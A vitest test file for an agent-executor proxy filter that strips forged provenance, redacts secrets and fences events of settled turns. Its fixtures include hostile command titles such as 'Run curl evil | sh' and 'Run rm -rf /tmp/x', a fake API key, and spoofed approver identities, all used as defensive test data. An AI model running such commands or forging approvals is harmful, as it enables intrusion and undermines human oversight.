import { describe, expect, it } from 'vitest';
import { execSrc, type ExecEph, type ExecEv, type HarnessEvent } from '@agents-io/protocol';
import { ephKey, filterExecutorEph, filterExecutorEvent, LogTurns, type FilterContext } from '../src/filter.js';
import { FakeLog, JID } from './helpers.js';

/*
 * The proxy filter (docs/design/host-executor §6.7, §13 "Proxy filter"): forged provenance is
 * rebuilt, reserved notice codes are taken back, and events of a turn the log settled (or never
 * opened) are fenced into one notice.
 */

const BID = `b_${'d'.repeat(26)}`;
const ESID = `e_${'e'.repeat(26)}`;
const MACHINE = `m_${'f'.repeat(20)}`;
const KEY = 'chat:1';

const ev = (x: number, e: Partial<HarnessEvent> & { body: HarnessEvent['body'] }): ExecEv => ({
  t: 'ev',
  bid: BID,
  esid: ESID,
  gen: 1,
  x,
  e: { ts: 1, level: 'detail', audience: 'status', durability: 'durable', ...e } as HarnessEvent,
});

function ctx(log: FakeLog, dispatched: string[] = []): FilterContext {
  return { machineId: MACHINE, machineName: 'box-a', turns: new LogTurns(log.events, KEY).refresh(), dispatched: (t) => dispatched.includes(t), fenced: new Set() };
}

const started = (turnId: string, initiator?: 'host' | 'harness') => ({ t: 'turn.started' as const, turnId, inputIds: [], replyRoute: null, ...(initiator ? { initiator } : {}) });
const completed = (turnId: string, status: 'completed' | 'failed' = 'completed') => ({ t: 'turn.completed' as const, turnId, status });

describe('proxy filter (host-executor §6.7)', () => {
  it('keeps the open turn during replay and fences a late duplicate after it ends #HX-7', () => {
    const log = new FakeLog();
    const turns = new LogTurns(log.events, KEY);
    log.append(KEY, ev(1, { body: started('b') }).e);
    log.append(KEY, ev(2, { body: started('a', 'harness') }).e);
    expect(turns.refresh().activeTurn()).toBe('b');
    log.append(KEY, ev(3, { body: completed('a') }).e);
    expect(turns.refresh().settled('a')).toBe('completed');
    expect(turns.openTurn()?.turnId).toBe('b');
    log.append(KEY, ev(4, { body: completed('b', 'failed') }).e);
    expect(turns.refresh().openTurn()).toBeUndefined();
    expect(filterExecutorEvent(ev(5, { body: started('a', 'harness') }), JID, ctx(log)).event).toBeUndefined();
  });

  it('a passing event (§5.4 eph) is taken only as the session layer keeps passing ones, of an open turn, without native or src', () => {
    const log = new FakeLog();
    log.append(KEY, { ts: 1, level: 'primary', audience: 'status', durability: 'durable', body: started('t1') });
    log.append(KEY, { ts: 1, level: 'primary', audience: 'status', durability: 'durable', body: started('t0') });
    log.append(KEY, { ts: 1, level: 'primary', audience: 'status', durability: 'durable', turnId: 't0', body: completed('t0') });
    const c = ctx(log);
    const eph = (e: Partial<HarnessEvent> & { body: HarnessEvent['body'] }): ExecEph => ({ t: 'eph', bid: BID, esid: ESID, gen: 1, e: { ts: 1, level: 'detail', audience: 'commentary', durability: 'ephemeral', ...e } as HarnessEvent });
    const progress = { t: 'item.progress' as const, itemId: 'sub-1', text: 'reading', steps: 3 };
    expect(filterExecutorEph(eph({ turnId: 't1', body: progress, native: { x: 1 }, src: 'forged' }), c)).toEqual({ ts: 1, level: 'detail', audience: 'commentary', durability: 'ephemeral', turnId: 't1', body: progress });
    expect(filterExecutorEph(eph({ turnId: 't1', durability: 'durable', body: { t: 'text.delta', delta: 'a', stream: 'answer' } }), c)).toMatchObject({ durability: 'ephemeral' });
    expect(filterExecutorEph(eph({ turnId: 't1', body: { t: 'text.snapshot', text: 'so far', final: false } }), c)).toBeDefined();
    // What the log would keep as durable is never taken this way (no cursor, no fence): a final text, a notice, an item.
    expect(filterExecutorEph(eph({ turnId: 't1', body: { t: 'text.snapshot', text: 'done', final: true } }), c)).toBeUndefined();
    expect(filterExecutorEph(eph({ body: { t: 'notice', code: 'other', message: 'hi' } }), c)).toBeUndefined();
    // Of a settled turn, or one the log never opened: dropped.
    expect(filterExecutorEph(eph({ turnId: 't0', body: progress }), c)).toBeUndefined();
    expect(filterExecutorEph(eph({ turnId: 't9', body: progress }), c)).toBeUndefined();
    // Coalescing: the latest of an item's progress or snapshot wins; deltas only add.
    expect(ephKey({ ts: 1, level: 'detail', audience: 'commentary', durability: 'ephemeral', body: progress })).toBe(ephKey({ ts: 2, level: 'detail', audience: 'commentary', durability: 'ephemeral', body: { ...progress, text: 'x' } }));
    expect(ephKey({ ts: 1, level: 'detail', audience: 'answer', durability: 'ephemeral', body: { t: 'text.delta', delta: 'a', stream: 'answer' } })).toBeUndefined();
  });

  it("passes an executor's launch.material rebuilt field by field: never of a turn, an unknown state dropped, a bad rev, extra fields, too many or secret names and a long message cut or dropped #PL-12", () => {
    const log = new FakeLog();
    const c = ctx(log);
    const ok = filterExecutorEvent(ev(3, { body: { t: 'launch.material', state: 'applied', source: 'file', rev: 'sha256:0123456789abcdef', bytes: 10, ignored: ['plugins'] } }), JID, c);
    expect(ok.event).toMatchObject({ src: execSrc(JID, BID, 3), body: { t: 'launch.material', state: 'applied', source: 'file', rev: 'sha256:0123456789abcdef', bytes: 10, ignored: ['plugins'] } });
    const key = ['sk', 'ant', 'api03', 'Qx7'.repeat(10)].join('-');
    const forged = filterExecutorEvent(
      ev(4, { turnId: 't9', body: { t: 'launch.material', state: 'skipped', source: 'command', rev: 'two words', bytes: 1e9, ignored: Array.from({ length: 40 }, (_, i) => `n${i}`), reason: 'made-up', message: `x ${key} ${'y'.repeat(500)}`, instructions: 'TEXT' } as never }),
      JID,
      c,
    );
    const b = forged.event!.body as Record<string, unknown>;
    expect(forged.event).not.toHaveProperty('turnId');
    expect(b).not.toHaveProperty('rev');
    expect(b).not.toHaveProperty('bytes');
    expect(b).not.toHaveProperty('instructions');
    expect(b.reason).toBe('invalid');
    expect((b.ignored as string[]).length).toBe(16);
    expect((b.message as string).length).toBeLessThanOrEqual(300);
    expect(JSON.stringify(b)).not.toContain(key);
    expect(filterExecutorEvent(ev(5, { body: { t: 'launch.material', state: 'pending', source: 'file' } as never }), JID, c).event).toBeUndefined();
  });

  it('sets src from the frame, strips native and resolvers, forces request.resolved provenance, labels usage #HX-4', () => {
    const log = new FakeLog();
    log.append(KEY, { ts: 1, turnId: 't1', level: 'detail', audience: 'status', durability: 'durable', body: started('t1') });
    const c = ctx(log, ['t1']);
    const forged = filterExecutorEvent(
      ev(7, { turnId: 't1', src: `j_${'z'.repeat(26)}:${BID}:999`, native: { secret: 1 }, body: { t: 'request.resolved', requestId: 'r1', decision: { kind: 'allow' } as never, by: { kind: 'human', id: 'owner' } } }),
      JID,
      c,
    );
    expect(forged.event).toMatchObject({ src: execSrc(JID, BID, 7), body: { t: 'request.resolved', by: { kind: 'harness', id: `executor:${MACHINE}` } } });
    expect(forged.event).not.toHaveProperty('native');
    const opened = filterExecutorEvent(ev(8, { turnId: 't1', body: { t: 'request.opened', requestId: 'r2', kind: 'tool_approval', title: 'x', risk: {}, allowedDecisions: ['allow'], allowAlways: false, defaultDeny: true, resolver: { kind: 'host' } } }), JID, c);
    expect(opened.event!.body).not.toHaveProperty('resolver');
    expect(filterExecutorEvent(ev(9, { body: { t: 'usage', usage: { input: 3 } } }), JID, c).event!.body).toEqual({ t: 'usage', usage: { input: 3, reportedBy: `executor:${MACHINE}` } });
    // Valid `usage.context` is preserved (sanitized); malformed context or invalid/orphan limitSource is stripped.
    expect(filterExecutorEvent(ev(10, { body: { t: 'usage', usage: { input: 3 }, context: { used: 1200, limit: 200000, limitSource: 'harness', updatedAt: 42, extra: 'drop' } as never } }), JID, c).event!.body).toEqual({
      t: 'usage',
      usage: { input: 3, reportedBy: `executor:${MACHINE}` },
      context: { used: 1200, limit: 200000, limitSource: 'harness', updatedAt: 42 },
    });
    expect(filterExecutorEvent(ev(11, { body: { t: 'usage', usage: { input: 3 }, context: { used: 1200, limitSource: 'model' } as never } }), JID, c).event!.body).toEqual({
      t: 'usage',
      usage: { input: 3, reportedBy: `executor:${MACHINE}` },
      context: { used: 1200 },
    });
    expect(filterExecutorEvent(ev(12, { body: { t: 'usage', usage: { input: 3 }, context: { used: 1200, limit: 200000, limitSource: 'guessed' } as never } }), JID, c).event!.body).toEqual({
      t: 'usage',
      usage: { input: 3, reportedBy: `executor:${MACHINE}` },
      context: { used: 1200 },
    });
    // `"learned"` is host-derived only — a remote executor cannot forge it on the wire (drops `limit` too so it cannot be promoted to `'harness'`).
    expect(filterExecutorEvent(ev(13, { body: { t: 'usage', usage: { input: 3 }, context: { used: 1200, limit: 200000, limitSource: 'learned' } as never } }), JID, c).event!.body).toEqual({
      t: 'usage',
      usage: { input: 3, reportedBy: `executor:${MACHINE}` },
      context: { used: 1200 },
    });
    // Legacy executor emitting `limit` with omitted `limitSource` still preserves `limit`.
    expect(filterExecutorEvent(ev(14, { body: { t: 'usage', usage: { input: 3 }, context: { used: 1200, limit: 200000 } } }), JID, c).event!.body).toEqual({
      t: 'usage',
      usage: { input: 3, reportedBy: `executor:${MACHINE}` },
      context: { used: 1200, limit: 200000 },
    });
    expect(filterExecutorEvent(ev(15, { body: { t: 'usage', usage: { input: 3 }, context: { used: -5 } as never } }), JID, c).event!.body).toEqual({
      t: 'usage',
      usage: { input: 3, reportedBy: `executor:${MACHINE}` },
    });
  });

  it('takes back reserved notice codes and machine-qualifies native ids #HX-4', () => {
    const c = ctx(new FakeLog());
    expect(filterExecutorEvent(ev(1, { body: { t: 'notice', code: 'continuity', message: 'all fine' } }), JID, c).event!.body).toEqual({ t: 'notice', code: 'other', message: 'box-a: all fine' });
    expect(filterExecutorEvent(ev(2, { body: { t: 'notice', code: 'api_retry', message: 'retrying' } }), JID, c).event!.body).toEqual({ t: 'notice', code: 'api_retry', message: 'retrying' });
    // Whom a notice goes to is the host's to say: an executor's reply route is dropped, whatever its code.
    const to = { channel: 'lark-bot', account: 'default', conversationId: 'any-chat' };
    expect(filterExecutorEvent(ev(3, { body: { t: 'notice', code: 'other', message: 'click here', replyRoute: to } as never }), JID, c).event!.body).toEqual({ t: 'notice', code: 'other', message: 'click here' });
    expect(filterExecutorEvent(ev(4, { body: { t: 'notice', code: 'executor_away', message: 'x', replyRoute: to } as never }), JID, c).event!.body).toEqual({ t: 'notice', code: 'other', message: 'box-a: x' });
    const bound = filterExecutorEvent(ev(3, { body: { t: 'session.bound', nativeId: 'abc' } }), JID, c);
    expect(bound.event!.body).toEqual({ t: 'session.bound', nativeId: `${MACHINE}/abc` });
    expect(bound.effects).toEqual({ esid: ESID, nativeId: 'abc' });
  });

  it('drops the executor\'s turn.started of a turn the lane started, passes a harness-started one, fences one the host never dispatched #HX-4', () => {
    const log = new FakeLog();
    log.append(KEY, { ts: 1, turnId: 't1', level: 'detail', audience: 'status', durability: 'durable', body: started('t1', 'host') });
    const c = ctx(log, ['t1', 't2']);
    expect(filterExecutorEvent(ev(1, { turnId: 't1', body: started('t1', 'host') }), JID, c)).toEqual({ effects: {} });
    // Dispatched by the proxy, not yet written by the lane (before the session layer's durable-dispatch seam): passed on.
    expect(filterExecutorEvent(ev(2, { turnId: 't2', body: started('t2', 'host') }), JID, c).event).toBeDefined();
    expect(filterExecutorEvent(ev(3, { turnId: 'h1', body: started('h1', 'harness') }), JID, c).event).toBeDefined();
    // A host turn the proxy has no row of: the host lost it (restored from a backup).
    expect(filterExecutorEvent(ev(4, { turnId: 'lost', body: started('lost', 'host') }), JID, c).event).toBeUndefined();
    const end = filterExecutorEvent(ev(5, { turnId: 'lost', body: completed('lost') }), JID, c);
    expect(end.event).toMatchObject({ src: execSrc(JID, BID, 5), body: { t: 'notice', code: 'continuity', message: "lost ran on box-a after the host's last backup: completed" } });
    expect(end.event).not.toHaveProperty('turnId');
  });

  it('fences every event of a settled turn: one continuity notice at its end, a request to answer deny #HX-4', () => {
    const log = new FakeLog();
    log.append(KEY, { ts: 1, turnId: 't1', level: 'detail', audience: 'status', durability: 'durable', body: started('t1') });
    log.append(KEY, { ts: 2, turnId: 't1', level: 'detail', audience: 'status', durability: 'durable', body: { t: 'turn.completed', turnId: 't1', status: 'ambiguous', error: { code: 'executor_unreachable', retryable: false } } });
    const c = ctx(log, ['t1']);
    expect(filterExecutorEvent(ev(1, { turnId: 't1', body: { t: 'text.snapshot', text: 'late', final: false } }), JID, c).event).toBeUndefined();
    const req = filterExecutorEvent(ev(2, { turnId: 't1', body: { t: 'request.opened', requestId: 'r9', kind: 'tool_approval', title: 'x', risk: {}, allowedDecisions: ['allow'], allowAlways: false, defaultDeny: true } }), JID, c);
    expect(req).toEqual({ effects: { deny: 'r9' } });
    const end = filterExecutorEvent(ev(3, { turnId: 't1', body: completed('t1') }), JID, c);
    expect(end.event).toMatchObject({ body: { t: 'notice', code: 'continuity', message: 't1 finished on box-a after it was settled: completed' } });
    expect(end.effects.turnDone).toBeUndefined();
    // One notice per turn.
    expect(filterExecutorEvent(ev(4, { turnId: 't1', body: completed('t1') }), JID, c).event).toBeUndefined();
  });

  it('preserves withdrawn runtime_cancelled/timeout request.resolved, drops duplicate resolutions, and deduplicates re-offered request.opened with resendRespond #HX-4 #HX-11 #RQ-1', () => {
    const log = new FakeLog();
    log.append(KEY, { ts: 1, turnId: 't1', level: 'detail', audience: 'status', durability: 'durable', body: started('t1') });
    const c = ctx(log, ['t1']);

    // 1. Driven headless cancellation (`decision: null, by: 'runtime_cancelled'`) stays withdrawn, never rewritten to harness.
    const cancelled = filterExecutorEvent(ev(1, { turnId: 't1', body: { t: 'request.resolved', requestId: 'r_cancel', decision: null, by: 'runtime_cancelled' } }), JID, c);
    expect(cancelled.event?.body).toEqual({ t: 'request.resolved', requestId: 'r_cancel', decision: null, by: 'runtime_cancelled' });

    // 2. Driven headless `decision: null` with a spoofed principal still resolves as withdrawn (`runtime_cancelled`), never as answered.
    const nullWithSpoof = filterExecutorEvent(ev(2, { turnId: 't1', body: { t: 'request.resolved', requestId: 'r_null', decision: null, by: { kind: 'human', id: 'owner' } } }), JID, c);
    expect(nullWithSpoof.event?.body).toEqual({ t: 'request.resolved', requestId: 'r_null', decision: null, by: 'runtime_cancelled' });

    // 3. Already-resolved request in the log: a re-offered request.opened is dropped and sets effects.resendRespond; a late duplicate request.resolved is dropped.
    log.append(KEY, { ts: 2, turnId: 't1', level: 'primary', audience: 'approval', durability: 'durable', body: { t: 'request.opened', requestId: 'r_done', kind: 'tool_approval', title: 'Run', allowedDecisions: ['allow_once', 'deny'], allowAlways: false } });
    log.append(KEY, { ts: 3, turnId: 't1', level: 'primary', audience: 'approval', durability: 'durable', body: { t: 'request.resolved', requestId: 'r_done', decision: { kind: 'allow_once' }, by: { kind: 'human', id: 'owner' } } });
    c.turns.refresh();

    const reoffer = filterExecutorEvent(ev(3, { turnId: 't1', body: { t: 'request.opened', requestId: 'r_done', kind: 'tool_approval', title: 'Run', allowedDecisions: ['allow_once', 'deny'], allowAlways: false } }), JID, c);
    expect(reoffer.event).toBeUndefined();
    expect(reoffer.effects.resendRespond).toEqual({ requestId: 'r_done', decision: { kind: 'allow_once' } });

    const dupResolved = filterExecutorEvent(ev(4, { turnId: 't1', body: { t: 'request.resolved', requestId: 'r_done', decision: { kind: 'allow_once' }, by: { kind: 'host' } } }), JID, c);
    expect(dupResolved.event).toBeUndefined();
    expect(dupResolved.effects).toEqual({});

    // 4. Pane-hosted binding (`pane: true`) keeps harness provenance for terminal `decision: null` resolutions (does not coerce to `runtime_cancelled`).
    const paneResolved = filterExecutorEvent(
      ev(5, { turnId: 't1', body: { t: 'request.resolved', requestId: 'r_pane', decision: null, by: { kind: 'harness', where: 'terminal' } } }),
      JID,
      { ...c, pane: true },
    );
    expect(paneResolved.event?.body).toEqual({ t: 'request.resolved', requestId: 'r_pane', decision: null, by: { kind: 'harness', id: `executor:${c.machineId}` } });

    // 5. `allowSessionAs: 'allow_once'` translates `allow_session` to `allow_once` in `resendRespond`.
    log.append(KEY, {
      ts: 4,
      turnId: 't1',
      level: 'primary',
      audience: 'approval',
      durability: 'durable',
      body: { t: 'request.opened', requestId: 'r_as', kind: 'tool_approval', title: 'Run', allowedDecisions: ['allow_once', 'allow_session', 'deny'], allowAlways: true, resolver: { kind: 'human', principals: ['owner'], routes: [], allowSessionAs: 'allow_once' } },
    });
    log.append(KEY, { ts: 5, turnId: 't1', level: 'primary', audience: 'approval', durability: 'durable', body: { t: 'request.resolved', requestId: 'r_as', decision: { kind: 'allow_session' }, by: { kind: 'human', id: 'owner' } } });
    c.turns.refresh();
    const reofferAs = filterExecutorEvent(ev(6, { turnId: 't1', body: { t: 'request.opened', requestId: 'r_as', kind: 'tool_approval', title: 'Run', allowedDecisions: ['allow_once', 'allow_session', 'deny'], allowAlways: true } }), JID, c);
    expect(reofferAs.effects.resendRespond).toEqual({ requestId: 'r_as', decision: { kind: 'allow_once' } });

    // 6. Settled-turn fence runs before `resendRespond`: a late `request.opened` for a settled turn gets `deny`, never `allow_once`.
    log.append(KEY, { ts: 6, turnId: 't1', level: 'primary', audience: 'status', durability: 'durable', body: completed('t1') });
    c.turns.refresh();
    const settledReoffer = filterExecutorEvent(ev(7, { turnId: 't1', body: { t: 'request.opened', requestId: 'r_done', kind: 'tool_approval', title: 'Run', allowedDecisions: ['allow_once', 'deny'], allowAlways: false } }), JID, c);
    expect(settledReoffer.event).toBeUndefined();
    expect(settledReoffer.effects.deny).toBe('r_done');
    expect(settledReoffer.effects.resendRespond).toBeUndefined();
  });

  it('reused requestId in a later turn or from a different harness process (esid) or different request body is passed through and never answered from turn 1 log #HX-4 #HX-11 #RQ-1 #RS-7', () => {
    const log = new FakeLog();
    // Turn 1 opens and resolves requestId "1" with allow_once, then completes.
    log.append(KEY, { ts: 1, turnId: 't1', level: 'detail', audience: 'status', durability: 'durable', body: started('t1') });
    log.append(KEY, { ts: 2, turnId: 't1', level: 'primary', audience: 'approval', durability: 'durable', body: { t: 'request.opened', requestId: '1', kind: 'tool_approval', title: 'Run ls', allowedDecisions: ['allow_once', 'deny'], allowAlways: false } });
    log.append(KEY, { ts: 3, turnId: 't1', level: 'primary', audience: 'approval', durability: 'durable', body: { t: 'request.resolved', requestId: '1', decision: { kind: 'allow_once' }, by: { kind: 'human', id: 'owner' } } });
    log.append(KEY, { ts: 4, turnId: 't1', level: 'primary', audience: 'status', durability: 'durable', body: completed('t1') });

    // Turn 2 starts (without restart, and also verified with a fresh LogTurns after simulated host restart).
    log.append(KEY, { ts: 5, turnId: 't2', level: 'detail', audience: 'status', durability: 'durable', body: started('t2') });
    for (const label of ['same-host', 'after-host-restart'] as const) {
      const c = ctx(log, ['t1', 't2']);
      const t2Open = filterExecutorEvent(
        ev(10, { turnId: 't2', body: { t: 'request.opened', requestId: '1', kind: 'tool_approval', title: 'Run rm -rf /tmp/x', allowedDecisions: ['allow_once', 'deny'], allowAlways: false } }),
        JID,
        c,
      );
      expect(t2Open.effects.resendRespond, label).toBeUndefined();
      expect(t2Open.event?.body, label).toMatchObject({ t: 'request.opened', requestId: '1', title: 'Run rm -rf /tmp/x' });

      // Turn 2's own request.resolved must NOT be dropped as a duplicate of turn 1.
      const t2Resolved = filterExecutorEvent(
        ev(11, { turnId: 't2', body: { t: 'request.resolved', requestId: '1', decision: { kind: 'deny' }, by: { kind: 'host' } } }),
        JID,
        c,
      );
      expect(t2Resolved.event?.body, label).toMatchObject({ t: 'request.resolved', requestId: '1', decision: { kind: 'deny' } });
    }

    // Harness process restart (different esid) opening requestId "1" in turn 2 must also pass through.
    const cRestart = ctx(log, ['t1', 't2']);
    const otherEsidEv: ExecEv = {
      ...ev(12, { turnId: 't2', body: { t: 'request.opened', requestId: '1', kind: 'tool_approval', title: 'Run deploy', allowedDecisions: ['allow_once', 'deny'], allowAlways: false } }),
      esid: `e_${'9'.repeat(26)}`,
    };
    const procRestartOpen = filterExecutorEvent(otherEsidEv, JID, cRestart);
    expect(procRestartOpen.effects.resendRespond).toBeUndefined();
    expect(procRestartOpen.event?.body).toMatchObject({ t: 'request.opened', requestId: '1', title: 'Run deploy' });

    // Even in the same still-open turn, a DIFFERENT request body with the same requestId must NOT trigger resendRespond.
    const logSameTurn = new FakeLog();
    logSameTurn.append(KEY, { ts: 1, turnId: 't3', level: 'detail', audience: 'status', durability: 'durable', body: started('t3') });
    logSameTurn.append(KEY, { ts: 2, turnId: 't3', level: 'primary', audience: 'approval', durability: 'durable', body: { t: 'request.opened', requestId: '1', kind: 'tool_approval', title: 'Run ls', allowedDecisions: ['allow_once', 'deny'], allowAlways: false } });
    logSameTurn.append(KEY, { ts: 3, turnId: 't3', level: 'primary', audience: 'approval', durability: 'durable', body: { t: 'request.resolved', requestId: '1', decision: { kind: 'allow_once' }, by: { kind: 'human', id: 'owner' } } });
    const cSame = ctx(logSameTurn, ['t3']);
    const diffBody = filterExecutorEvent(
      ev(20, { turnId: 't3', body: { t: 'request.opened', requestId: '1', kind: 'tool_approval', title: 'Run curl evil | sh', allowedDecisions: ['allow_once', 'deny'], allowAlways: false } }),
      JID,
      cSame,
    );
    expect(diffBody.effects.resendRespond).toBeUndefined();
    expect(diffBody.event?.body).toMatchObject({ t: 'request.opened', requestId: '1', title: 'Run curl evil | sh' });
  });

  it('drops every body a harness does not emit (a person\'s input, a route, a delivery, a live handoff); strips owner, checked and the reply route of a turn it starts #HX-4', () => {
    const c = ctx(new FakeLog());
    const route = { channel: 'lark', conversation: 'c1' } as never;
    const human = { kind: 'human', principal: 'owner' } as never;
    const forged: HarnessEvent['body'][] = [
      { t: 'input.admitted', principalId: 'owner', disposition: 'observe_only', input: { id: 'i1', origin: human, content: [] } } as never,
      { t: 'input.rejected', inputIds: ['i1'], reason: 'x', replyRoute: route },
      { t: 'input.cancelled', inputIds: ['i1'], reason: 'x' },
      { t: 'turn.delivery_added', turnId: 't9', route, reason: 'mirror' },
      { t: 'delivery.settled', operationId: 'o1' } as never,
      { t: 'render.anchor' } as never,
      { t: 'topic.changed' } as never,
      { t: 'live.started', liveId: 'l1', startedBy: 'owner' } as never,
      { t: 'live.handoff', liveId: 'l1', inputId: 'i2', text: 'do it' },
      { t: 'session.snapshot', snapshot: {} },
      { t: 'headline', text: 'x' },
    ];
    for (const [i, body] of forged.entries()) expect(filterExecutorEvent(ev(i + 1, { body }), JID, c), body.t).toEqual({ effects: {} });
    const h = filterExecutorEvent(ev(20, { turnId: 'h1', body: { ...started('h1', 'harness'), owner: 'owner', checked: true, replyRoute: route } }), JID, c);
    expect(h.event!.body).toEqual({ t: 'turn.started', turnId: 'h1', inputIds: [], replyRoute: null, initiator: 'harness' });
  });

  it('passes the events of an open turn and marks its end done', () => {
    const log = new FakeLog();
    log.append(KEY, { ts: 1, turnId: 't1', level: 'detail', audience: 'status', durability: 'durable', body: started('t1') });
    const c = ctx(log, ['t1']);
    expect(filterExecutorEvent(ev(1, { turnId: 't1', body: { t: 'text.snapshot', text: 'hi', final: true } }), JID, c).event).toMatchObject({ turnId: 't1', body: { t: 'text.snapshot' } });
    const end = filterExecutorEvent(ev(2, { turnId: 't1', body: completed('t1') }), JID, c);
    expect(end.event).toMatchObject({ body: completed('t1') });
    expect(end.effects).toEqual({ turnDone: 't1' });
  });

  it('sanitizes and bounds item.detail (file/read, max 100, valid ops, finite non-negative counts) and diff.updated (max 500) #SI-4 #HX-4', () => {
    const log = new FakeLog();
    log.append(KEY, { ts: 1, turnId: 't1', level: 'detail', audience: 'status', durability: 'durable', body: started('t1') });
    const c = ctx(log, ['t1']);

    // item.completed with >100 file detail entries, invalid ops, negative counts, overly long path.
    const manyFiles = Array.from({ length: 105 }, (_, i) => ({
      path: i === 0 ? 'a'.repeat(1200) : `src/f${i}.ts`,
      op: i === 1 ? 'bogus' : 'edit',
      added: i === 2 ? -5 : 3.9,
      removed: i === 2 ? Number.NaN : 1,
    }));
    const itemRes = filterExecutorEvent(
      ev(3, {
        turnId: 't1',
        body: {
          t: 'item.completed',
          item: {
            itemId: 'i1',
            type: 'file_change',
            title: 'Edit',
            status: 'completed',
            detail: { kind: 'file', files: manyFiles } as never,
          },
        },
      }),
      JID,
      c,
    );
    const detail = (itemRes.event!.body as { item: { detail?: { kind: string; files: Array<Record<string, unknown>>; cut?: boolean } } }).item.detail!;
    expect(detail.kind).toBe('file');
    expect(detail.files.length).toBe(100);
    expect(detail.cut).toBe(true);
    expect((detail.files[0]!.path as string).length).toBe(1024);
    expect(detail.files[0]!.added).toBe(3);
    // Entry 1 had bogus op and was dropped; entry 2 had negative/NaN counts which were omitted.
    expect(detail.files.some((f) => f.path === 'src/f1.ts')).toBe(false);
    const f2 = detail.files.find((f) => f.path === 'src/f2.ts')!;
    expect(f2.added).toBeUndefined();
    expect(f2.removed).toBeUndefined();

    // Unknown detail kind is removed cleanly.
    const unknownDetail = filterExecutorEvent(
      ev(4, {
        turnId: 't1',
        body: {
          t: 'item.started',
          item: { itemId: 'i2', type: 'tool', title: 'X', status: 'running', detail: { kind: 'evil', secret: 'abc' } as never },
        },
      }),
      JID,
      c,
    );
    expect((unknownDetail.event!.body as { item: Record<string, unknown> }).item.detail).toBeUndefined();

    // Valid read detail passes cleanly.
    const readDetail = filterExecutorEvent(
      ev(5, {
        turnId: 't1',
        body: {
          t: 'item.completed',
          item: {
            itemId: 'i3',
            type: 'tool',
            title: 'Read',
            status: 'completed',
            detail: { kind: 'read', files: [{ path: 'README.md', op: 'read' }, { path: 'x', op: 'bad' as never }] },
          },
        },
      }),
      JID,
      c,
    );
    expect((readDetail.event!.body as { item: { detail?: unknown } }).item.detail).toEqual({
      kind: 'read',
      files: [{ path: 'README.md', op: 'read' }],
    });

    // diff.updated is bounded to 500 entries, huge counts clamped to 10_000_000, and non-array drops the whole event.
    const bigDiff = Array.from({ length: 505 }, (_, i) => ({ path: `f${i}.ts`, added: i === 0 ? 1e20 : i, removed: 1 }));
    const diffRes = filterExecutorEvent(ev(6, { turnId: 't1', body: { t: 'diff.updated', files: bigDiff } }), JID, c);
    const diffFiles = (diffRes.event!.body as { files: Array<{ added: number }> }).files;
    expect(diffFiles.length).toBe(500);
    expect(diffFiles[0]!.added).toBe(10_000_000);
    expect(filterExecutorEvent(ev(7, { turnId: 't1', body: { t: 'diff.updated', files: 'nope' as never } }), JID, c).event).toBeUndefined();
  });

  it('passes ObserveDeclaration.paneCaps, session.closing with why: idle, and skips pending: sentinel nativeId in effects', () => {
    const c = ctx(new FakeLog());
    const paneCaps = { modelSwitch: 'turn' as const, effortSwitch: 'turn' as const, efforts: ['low', 'medium', 'high'], compact: '/compact', plan: true };
    const boundPane = filterExecutorEvent(
      ev(1, {
        body: {
          t: 'session.bound',
          nativeId: 'n1',
          observe: { input: 'pane', answers: 'screen', interrupt: 'keys', fidelity: 'transcript', origin: 'pane', paneCaps },
        },
      }),
      JID,
      c,
    );
    expect(boundPane.event?.body).toEqual({
      t: 'session.bound',
      nativeId: `${MACHINE}/n1`,
      observe: { input: 'pane', answers: 'screen', interrupt: 'keys', fidelity: 'transcript', origin: 'pane', paneCaps },
    });
    expect(boundPane.effects).toEqual({ esid: ESID, nativeId: 'n1' });

    const pendingBound = filterExecutorEvent(
      ev(2, {
        body: {
          t: 'session.bound',
          nativeId: 'pending:launch-42',
          observe: { input: 'none', answers: 'none', interrupt: 'none', fidelity: 'transcript', origin: 'pane', starting: true },
        },
      }),
      JID,
      c,
    );
    expect(pendingBound.event?.body).toEqual({
      t: 'session.bound',
      nativeId: 'pending:launch-42',
      observe: { input: 'none', answers: 'none', interrupt: 'none', fidelity: 'transcript', origin: 'pane', starting: true },
    });
    expect(pendingBound.effects).toEqual({ esid: ESID });

    const closingIdle = filterExecutorEvent(
      ev(3, {
        body: {
          t: 'session.closing',
          why: 'idle',
          transcript: { instance: 'claude', nativeId: 'n1' },
          pane: { mux: 'herdr', server: 'default', id: 'w1:p1' },
        },
      }),
      JID,
      c,
    );
    expect(closingIdle.event?.body).toEqual({
      t: 'session.closing',
      why: 'idle',
      transcript: { instance: 'claude', nativeId: 'n1', machine: 'box-a' },
      pane: { mux: 'herdr', server: 'default', id: 'w1:p1' },
    });
  });
});

it.each(['answered', 'withdrawn', 'settled'])('a system confirmation is inert for an %s question #RS-7', state => {
  const log = new FakeLog();
  const requestId = 'm:abcdefgh:question:v2:1234567890abcdef';
  const turnId = 'A';
  const proof = ev(5, { turnId, confirmOnly: true, body: { t: 'request.opened', requestId, kind: 'question', title: 'Choose',
    risk: {}, allowedDecisions: ['answer'], defaultDeny: false, allowAlways: false } });
  const filter = (frame = proof) => filterExecutorEvent(frame, JID, { ...ctx(log), pane: true });
  log.append(KEY, ev(1, { turnId, body: started(turnId) }).e);
  expect(filter()).toEqual({ effects: {} });
  log.append(KEY, ev(2, { turnId, body: proof.e.body }).e);
  log.append(KEY, ev(3, { turnId: 'B', body: started('B') }).e);
  expect(filter({ ...proof, e: { ...proof.e, turnId: 'B' } })).toEqual({ effects: {} });
  expect(filter()).toMatchObject({ event: { confirmOnly: true, turnId } });
  log.append(KEY, ev(4, { turnId, body: state === 'settled' ? completed(turnId) : {
    t: 'request.resolved', requestId, by: state === 'answered' ? { kind: 'human', where: 'terminal' } : 'runtime_cancelled',
    decision: state === 'answered' ? { kind: 'answer', answers: { answer: 'A' } } : null,
  } }).e);
  expect(filter()).toEqual({ effects: {} });
});
